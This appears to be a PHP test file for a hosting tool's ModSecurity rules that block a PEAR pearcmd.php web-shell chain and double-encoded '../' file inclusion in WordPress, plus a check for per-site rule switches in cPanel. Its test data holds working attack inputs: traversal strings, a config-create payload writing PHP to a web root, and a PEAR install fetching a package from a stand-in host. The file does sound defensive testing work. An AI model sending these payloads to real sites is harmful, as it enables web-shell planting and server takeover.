<?php
/**
 * The WAF blocks PEAR's installer and ../ in template parameters.
 *
 * Production, 3 Dec 2026, one IP in 30 seconds: GET /wp-json/wp/v2/pages, then
 * POST /?page_id=N&pagename=templates%252f%252e%252e%252f...%252fwp-links-opml
 * (double-encoded ../, so the theme included any .php), then
 * POST /?+config-create+/<?=...?>+/path/x.php through pearcmd.php: a web shell.
 * Rules 30110-30113 in our own config refuse each step; benign requests that
 * look close (searches, ?download=1, normal pagename) pass. The match is run
 * here as ModSecurity runs it (ARGS decoded once, then the rule's
 * t:urlDecodeUni steps); docker/waf-pear.sh runs the real module.
 *
 * Also: which vhosts the WAF does not cover. Not the 3 Dec cause: prod logs
 * show no blocks on any account from 1 to 10 Dec, a server-wide gap. A
 * per-domain "SecRuleEngine Off" in cPanel's userdata includes is the per-site
 * form of that gap, and is now reported, never edited.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';

$cdir = $ctx['sandbox'] . '/wafconf-pear'; $idir = $ctx['sandbox'] . '/wafinc-pear';
@mkdir($cdir, 0700, true); @mkdir($idir, 0700, true);
WAFInstaller::setConfDir($cdir);
WAFInstaller::setIncludeDir($idir);
WAFInstaller::setRunner(function (string $cmd) { return ['out' => 'Syntax OK', 'code' => 0]; });
$set = WAFInstaller::setMode('on');
t_ok(!empty($set['success']), 'the config is written against the sandbox');
$conf = (string) @file_get_contents($cdir . '/serverscrub-waf.conf');
file_put_contents($ctx['sandbox'] . '/waf-pear.conf', $conf);   // for the real-module run

// Every rule: variables, regex, decode count, action.
preg_match_all('/SecRule\s+(\S+)\s+"@rx ((?:[^"\\\\]|\\\\.)*)"\s*\\\\\s*\n\s*"id:(3011\d),([^"]*)"/', $conf, $m, PREG_SET_ORDER);
$rules = [];
foreach ($m as $r) { $rules[$r[3]] = ['vars' => $r[1], 'rx' => $r[2], 'dec' => substr_count($r[4], 't:urlDecodeUni'), 'act' => $r[4]]; }
t_eq([30110, 30111, 30112, 30113], array_keys($rules), 'four PEAR/LFI rules are in our own config');
foreach ($rules as $id => $r) {
    t_ok(strpos($r['act'], 'deny') !== false && strpos($r['act'], 'phase:2') !== false, "rule $id denies, in phase 2 so POST bodies are read");
}

/** As ModSecurity: the variables a rule reads, decoded once (ARGS) or raw (QUERY_STRING), then its transforms. */
$hit = function (array $req) use ($rules): array {
    $q = $req['q'] ?? ''; $body = $req['body'] ?? '';
    $args = []; $names = [];
    foreach ([$q, $body] as $s) {
        foreach ($s === '' ? [] : explode('&', $s) as $kv) {
            $p = explode('=', $kv, 2);
            $n = urldecode($p[0]); $names[] = $n; $args[$n] = isset($p[1]) ? urldecode($p[1]) : '';
        }
    }
    $out = [];
    foreach ($rules as $id => $r) {
        $vals = [];
        foreach (explode('|', $r['vars']) as $v) {
            if ($v === 'REQUEST_URI') { $vals[] = ($req['path'] ?? '/') . ($q !== '' ? '?' . $q : ''); }
            elseif ($v === 'QUERY_STRING') { $vals[] = $q; }
            elseif ($v === 'REQUEST_BODY') { $vals[] = $body; }
            elseif ($v === 'ARGS') { $vals = array_merge($vals, array_values($args)); }
            elseif ($v === 'ARGS_NAMES') { $vals = array_merge($vals, $names); }
            elseif (strncmp($v, 'ARGS:', 5) === 0) {     // ModSecurity matches ARGS:name case-insensitively
                foreach ($args as $n => $a) { if (strcasecmp($n, substr($v, 5)) === 0) { $vals[] = $a; } }
            }
        }
        foreach ($vals as $val) {
            for ($i = 0; $i < $r['dec']; $i++) { $val = rawurldecode(str_replace('+', ' ', $val)); }
            if (preg_match('/' . str_replace('/', '\/', $r['rx']) . '/', $val)) { $out[] = (string) $id; break; }
        }
    }
    return $out;
};

$tr = 'templates%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fwp-links-opml';
$attacks = [
    'the LFI from production: pagename with double-encoded ../' => [['q' => "page_id=12&pagename=$tr"], '30113'],
    'the same three deep (%25252e)' => [['q' => 'pagename=a%25252f%25252e%25252e%25252fx'], '30113'],
    'the same in a POST body' => [['q' => 'page_id=12', 'body' => "pagename=$tr"], '30113'],
    'a template parameter with plain ../' => [['q' => 'template=../../wp-config'], '30113'],
    'PEAR config-create as the query string' => [['q' => '+config-create+/%3C?=1;?%3E+/home/u/public_html/x.php'], '30111'],
    'PEAR install as the query string' => [['q' => '+install+--installroot+/tmp+http://x.test/a.tgz'], '30111'],
    'config-create inside a parameter' => [['q' => 'x=1&c=+config-create+/a'], '30112'],
    'pearcmd named in the path' => [['path' => '/index.php', 'q' => 'page=../../usr/share/pear/pearcmd'], '30110'],
    'pearcmd in a POST body' => [['body' => 'file=/usr/local/lib/php/pearcmd.php'], '30110'],
];
foreach ($attacks as $what => [$req, $id]) {
    t_ok(in_array($id, $hit($req), true), "$what: refused by $id (got " . implode(',', $hit($req)) . ')');
}
$benign = [
    'a search for how to install WordPress' => ['q' => 's=how+to+install+wordpress'],
    'a download link' => ['q' => 'download=123'],
    'a bare ?download' => ['q' => 'download'],
    'a normal pagename' => ['q' => 'pagename=about-us'],
    'a nested page' => ['q' => 'pagename=services%2Fweb-design'],
    'an Elementor preview' => ['q' => 'elementor-preview=42&ver=1700000000'],
    'Elementor saving through admin-ajax' => ['path' => '/wp-admin/admin-ajax.php', 'body' => 'action=elementor_ajax&actions=%7B%22save%22%3A%7B%7D%7D'],
    'a page builder template choice' => ['q' => 'template=elementor_canvas'],
    'relative links in post content' => ['body' => 'content=%3Ca+href%3D%22..%2Fabout%22%3E'],
    'a post that mentions config-create (Shakaal 4.40.5: was 403)' => ['body' => 'content=Use+pear+config-create+then+install+the+package'],
];
foreach ($benign as $what => $req) {
    t_eq([], $hit($req), "$what: passes");
}

// Coverage: per-domain switches in cPanel's userdata includes.
$cb = $ctx['sandbox'] . '/wafcov';
$ud = "$cb/etc/apache2/conf.d/userdata";
@mkdir("$ud/std/2_4/acct1/site-one.test", 0755, true);
@mkdir("$ud/ssl/2_4/acct1/site-one.test", 0755, true);
@mkdir("$ud/std/2_4/acct2", 0755, true);
@mkdir("$ud/std/2_4/acct3/site-three.test", 0755, true);
file_put_contents("$ud/std/2_4/acct1/site-one.test/modsec.conf", "<IfModule mod_security2.c>\nSecRuleEngine Off\n</IfModule>\n");
file_put_contents("$ud/ssl/2_4/acct1/site-one.test/modsec.conf", "<IfModule mod_security2.c>\nSecRuleEngine Off\n</IfModule>\n");
file_put_contents("$ud/std/2_4/acct2/waf.conf", "SecRuleRemoveById 30110 30111\n");
file_put_contents("$ud/std/2_4/acct3/site-three.test/php.conf", "# SecRuleEngine Off\nphp_value memory_limit 256M\n");
WAF::setCoverageBase($cb);
$c = WAF::coverageGaps();
t_eq(4, $c['checked'], 'every userdata include is read');
t_eq(3, count($c['gaps']), 'two engine-off switches and one rule removal; a commented line is not a gap');
$by = [];
foreach ($c['gaps'] as $g) { $by[] = $g['user'] . '/' . $g['domain'] . ': ' . $g['directive']; }
sort($by);
t_eq(['acct1/site-one.test: SecRuleEngine Off', 'acct1/site-one.test: SecRuleEngine Off', 'acct2/: SecRuleRemoveById 30110 30111'], $by,
     'each gap is named by domain where it is per domain, by account where it covers all its domains');
t_ok(!$c['truncated'], 'not truncated below the cap');
$src = (string) file_get_contents($ctx['repo'] . '/backend/cron/scheduler.php');
t_contains($src, "'wafcoverage' => [", 'the scheduler reports coverage gaps hourly');
